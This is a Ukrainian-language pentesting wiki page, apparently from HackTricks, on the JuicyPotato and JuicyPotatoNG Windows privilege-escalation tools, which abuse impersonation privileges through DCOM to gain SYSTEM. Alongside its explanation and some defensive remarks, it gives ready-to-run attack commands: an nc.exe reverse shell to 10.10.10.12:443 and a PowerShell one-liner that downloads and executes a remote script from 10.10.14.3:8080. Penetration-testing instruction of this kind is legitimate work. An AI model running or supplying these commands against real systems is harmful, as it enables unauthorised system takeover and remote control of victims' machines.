# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato застарів. Зазвичай він працює у версіях Windows до Windows 10 1803 / Windows Server 2016. Зміни, внесені Microsoft починаючи з Windows 10 1809 / Server 2019, порушили роботу оригінального методу. Для цих і новіших збірок розгляньте сучасні альтернативи, як-от PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato та інші. Актуальні варіанти та інструкції з використання дивіться на сторінці нижче.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (зловживання привілеями золотого рівня) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Покращена версія_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, із додаванням трохи «соку», тобто **ще один інструмент локального підвищення привілеїв — від облікових записів служб Windows до NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Завантажити juicypotato можна з [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Коротко про сумісність

- Надійно працює до Windows 10 1803 і Windows Server 2016, якщо поточний контекст має привілей SeImpersonatePrivilege або SeAssignPrimaryTokenPrivilege.
- Роботу порушили заходи посилення захисту Microsoft у Windows 10 1809 / Windows Server 2019 і новіших версіях. Для цих збірок використовуйте наведені вище альтернативи.

### Підсумок <a href="#summary" id="summary"></a>

[**З файлу Readme Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) та його [варіанти](https://github.com/decoder-it/lonelypotato) використовують ланцюжок підвищення привілеїв, заснований на [служби](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) з прослуховувачем MiTM на `127.0.0.1:6666`, за наявності привілею `SeImpersonate` або `SeAssignPrimaryToken`. Під час аналізу збірки Windows ми виявили конфігурацію, у якій `BITS` було навмисно вимкнено, а порт `6666` уже використовувався.

Ми вирішили озброїти [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **зустрічайте Juicy Potato**.

> Теоретичні відомості дивіться в статті [Rotten Potato — підвищення привілеїв від облікових записів служб до SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/), а також переходьте за посиланнями та переглядайте джерела.<sup>[[4]](#references)</sup>

Окрім `BITS`, можна зловживати кількома COM-серверами. Вони мають лише:

1. дозволяти створення екземпляра поточним користувачем, зазвичай «користувачем служби», який має привілеї імперсоналізації
2. реалізовувати інтерфейс `IMarshal`
3. працювати від імені користувача з підвищеними привілеями (SYSTEM, Administrator, …)

Після тестування ми склали й перевірили великий список [цікавих CLSID](http://ohpe.it/juicy-potato/CLSID/) у кількох версіях Windows.

### Соковиті подробиці <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato дає змогу:<sup>[[1]](#references)</sup>

- **Цільовий CLSID** _виберіть будь-який потрібний CLSID._ [_Тут_](http://ohpe.it/juicy-potato/CLSID/) _можна знайти список, упорядкований за версіями ОС._
- **Порт прослуховування COM** _задайте бажаний порт прослуховування COM (замість жорстко заданого 6666, переданого через маршалінг)_
- **IP-адреса прослуховування COM** _прив’яжіть сервер до будь-якої IP-адреси_
- **Режим створення процесу** _залежно від привілеїв користувача, від імені якого виконується імперсонація, можна вибрати:_
  - `CreateProcessWithToken` (потрібен `SeImpersonate`)
  - `CreateProcessAsUser` (потрібен `SeAssignPrimaryToken`)
  - `both`
- **Процес для запуску** _запустіть виконуваний файл або скрипт у разі успішної експлуатації_
- **Аргументи процесу** _налаштуйте аргументи запущеного процесу_
- **Адреса RPC-сервера** _для прихованого підходу можна автентифікуватися на зовнішньому RPC-сервері_
- **Порт RPC-сервера** _знадобиться, якщо ви хочете автентифікуватися на зовнішньому сервері, а брандмауер блокує порт `135`…_
- **ТЕСТОВИЙ режим** _переважно для тестування, наприклад CLSID. Він створює DCOM і виводить користувача токена. Див._ [_тут про тестування_](http://ohpe.it/juicy-potato/Test/)

### Використання <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Наостанок <a href="#final-thoughts" id="final-thoughts"></a>

[**З файлу Readme JuicyPotato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Якщо користувач має привілеї `SeImpersonate` або `SeAssignPrimaryToken`, то ви — **SYSTEM**.

Запобігти зловживанню всіма цими COM-серверами майже неможливо. Можна спробувати змінити дозволи для цих об’єктів через `DCOMCNFG`, але бажаємо успіху — це буде непросто.

Насправді потрібно захищати конфіденційні облікові записи та програми, що працюють від імені облікових записів `* SERVICE`. Зупинка `DCOM` безперечно перешкодить цій експлуатації, але може серйозно вплинути на базову ОС.

Джерело: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG повертає можливість локального підвищення привілеїв у стилі JuicyPotato в сучасній Windows, поєднуючи:<sup>[[2]](#references)</sup>
- Розв’язання OXID через DCOM до локального RPC-сервера на вибраному порту, що дає змогу уникнути старого прослуховувача на жорстко заданій адресі 127.0.0.1:6666.
- Перехоплення SSPI для захоплення вхідної автентифікації SYSTEM та імперсонації від її імені без потреби у RpcImpersonateClient; це також дає змогу використовувати CreateProcessAsUser, коли наявний лише SeAssignPrimaryTokenPrivilege.
- Хитрощі для обходу обмежень активації DCOM (наприклад, колишньої вимоги належати до групи INTERACTIVE під час роботи з класами PrintNotify / ActiveX Installer Service).

Важливі примітки (поведінка змінювалася в різних збірках):<sup>[[2]](#references)</sup>
- Вересень 2022 року: початковий метод працював у підтримуваних версіях Windows 10/11 і Windows Server за допомогою «трюку з INTERACTIVE».
- Оновлення від авторів за січень 2023 року: згодом Microsoft заблокувала трюк з INTERACTIVE. Інший CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) відновлює можливість експлуатації, але, згідно з їхньою публікацією, лише у Windows 11 / Server 2022.

Основне використання (інші прапорці див. у довідці):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Якщо ви працюєте з Windows 10 1809 / Server 2019, де класичний JuicyPotato виправлено, скористайтеся альтернативами, на які є посилання вгорі (RoguePotato, PrintSpoofer, EfsPotato/GodPotato тощо). NG може бути доречним у певних ситуаціях — залежно від збірки та стану служби.

## <span class="translation-source-anchor" id="examples"></span>Приклади

Примітка: перелік CLSID, які можна спробувати, наведено на [цій сторінці](https://ohpe.it/juicy-potato/CLSID/).

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Отримати зворотне shell-з’єднання через nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Зворотне з’єднання через PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Запустити новий CMD (якщо у вас є доступ через RDP)

![Зворотне з’єднання через PowerShell — запуск нового CMD (якщо у вас є доступ через RDP): Запустити новий CMD (якщо у вас є доступ через RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Проблеми з CLSID

Часто CLSID, який JuicyPotato використовує за замовчуванням, **не працює** , і експлойт завершується невдало. Зазвичай доводиться кілька разів спробувати, щоб знайти **робочий CLSID**. Щоб отримати список CLSID для певної операційної системи, відвідайте цю сторінку:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Перевірка CLSID**

Спершу вам знадобляться деякі виконувані файли, окрім juicypotato.exe.

Завантажте [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) і підключіть його у сеансі PS, а потім завантажте та запустіть [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Цей скрипт створить список можливих CLSID для перевірки.

Потім завантажте [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat) (змініть шляхи до списку CLSID і виконуваного файла juicypotato) та запустіть його. Скрипт почне перевіряти кожен CLSID, і **зміна номера порту означатиме, що CLSID спрацював**.

**Перевірте** робочі CLSID **за допомогою параметра -c**

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Файл README Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Ще один шанс для JuicyPotato: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Сторінка проєкту Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato — підвищення привілеїв від облікових записів служб до SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
